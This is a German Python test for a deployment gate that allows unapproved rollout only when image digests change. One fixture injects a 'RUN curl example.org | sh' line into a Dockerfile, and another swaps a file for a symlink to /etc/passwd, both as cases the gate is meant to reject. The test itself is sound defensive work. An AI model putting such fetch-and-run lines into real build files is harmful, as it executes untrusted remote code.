#!/usr/bin/env python3
"""Test von deploy/nur_images.py: Nur ein Unterschied allein in den Digests derselben Images darf ohne Freigabe live gehen.
Echtes Git in einem Wegwerf-Ordner; jeder Fall ist ein Commit auf dem gleichen Ausgangsstand."""
import os
import subprocess
import sys
import tempfile
from pathlib import Path

SKRIPT = Path(__file__).resolve().parents[2] / 'deploy' / 'nur_images.py'
A, B, C = 'a' * 64, 'b' * 64, 'c' * 64
COMPOSE = f'services:\n  app:\n    image: php:8.3-apache@sha256:{A}\n  db:\n    image: postgres:17-alpine@sha256:{B}\n'
DOCKER = f'FROM php:8.3-apache@sha256:{A}\nRUN true\n'
res = []


def check(name, bedingung, info=''):
    res.append(bool(bedingung))
    print(('PASS ' if bedingung else 'FAIL ') + name + (f'  {info}' if info and not bedingung else ''))


with tempfile.TemporaryDirectory() as t:
    def git(*a):
        return subprocess.run(['git', '-c', 'user.name=t', '-c', 'user.email=t@t', *a], cwd=t, check=True, capture_output=True, text=True).stdout.strip()

    def schreiben(name, inhalt):
        (Path(t) / name).write_text(inhalt, encoding='utf-8')

    git('init', '-q', '-b', 'main')
    schreiben('docker-compose.yml', COMPOSE); schreiben('Dockerfile', DOCKER); schreiben('index.php', '<?php echo 1;\n')
    git('add', '-A'); git('commit', '-qm', 'A')
    basis = git('rev-parse', 'HEAD')

    def fall(tun):
        """(Ende, Ausgabe) für einen Commit mit genau dieser Änderung"""
        git('checkout', '-q', '-f', basis); git('clean', '-qfd')
        tun()
        git('add', '-A'); git('commit', '-qm', 'x', '--allow-empty')
        r = subprocess.run([sys.executable, str(SKRIPT), basis, git('rev-parse', 'HEAD')], cwd=t, capture_output=True, text=True)
        return r.returncode, r.stdout + r.stderr

    def beide(neu):
        schreiben('docker-compose.yml', COMPOSE.replace(A, neu)); schreiben('Dockerfile', DOCKER.replace(A, neu))

    code, aus = fall(lambda: beide(C))
    check('neuer Digest derselben Fassung an allen Stellen: erlaubt, je Image eine Zeile', code == 0 and aus == f'php:8.3-apache {A[:12]} → {C[:12]}\n', aus)
    for name, tun in {
        'gar keine Änderung': lambda: None,
        'zusätzlich eine Zeile Programmcode': lambda: (beide(C), schreiben('index.php', '<?php echo 2;\n')),
        'nur Programmcode': lambda: schreiben('index.php', '<?php echo 2;\n'),
        'andere Fassung (8.3 → 8.4)': lambda: schreiben('Dockerfile', DOCKER.replace('8.3', '8.4').replace(A, C)),
        'anderes Image': lambda: schreiben('Dockerfile', DOCKER.replace('php:', 'boese/php:').replace(A, C)),
        'andere Registry': lambda: schreiben('Dockerfile', DOCKER.replace('php:', 'example.org/php:').replace(A, C)),
        'weitere Zeile neben dem Digest': lambda: schreiben('Dockerfile', DOCKER.replace(A, C) + 'RUN curl example.org | sh\n'),
        'Text direkt hinter dem Digest': lambda: schreiben('Dockerfile', DOCKER.replace(A, C + 'x')),
        'Digest entfernt (gleitende Fassung)': lambda: schreiben('Dockerfile', DOCKER.replace('@sha256:' + A, '')),
        'zu kurzer Digest': lambda: schreiben('Dockerfile', DOCKER.replace(A, C[:63])),
        'neue Datei': lambda: (beide(C), schreiben('neu.php', '<?php\n')),
        'Datei gelöscht': lambda: (beide(C), (Path(t) / 'index.php').unlink()),
        'Datei umbenannt': lambda: (beide(C), (Path(t) / 'index.php').rename(Path(t) / 'start.php')),
        'Datei ausführbar gemacht': lambda: (beide(C), os.chmod(Path(t) / 'index.php', 0o755)),
        'Datei durch Verweis ersetzt': lambda: (beide(C), (Path(t) / 'index.php').unlink(), (Path(t) / 'index.php').symlink_to('/etc/passwd')),
        'dasselbe Image mit zwei verschiedenen neuen Digests': lambda: (beide(C), schreiben('Dockerfile', DOCKER.replace(A, 'd' * 64))),
    }.items():
        code, aus = fall(tun)
        check(f'{name}: nicht ohne Freigabe', code == 1 and aus.strip(), (code, aus))
    r = subprocess.run([sys.executable, str(SKRIPT), basis, 'main'], cwd=t, capture_output=True, text=True)
    check('kein vollständiger Commit angegeben: Fehler', r.returncode == 2)
    r = subprocess.run([sys.executable, str(SKRIPT), basis, 'f' * 40], cwd=t, capture_output=True, text=True)
    check('unbekannter Commit: Fehler, nicht „erlaubt“', r.returncode == 2, r.stderr)

print(f'{sum(res)}/{len(res)} passed')
sys.exit(0 if all(res) else 1)
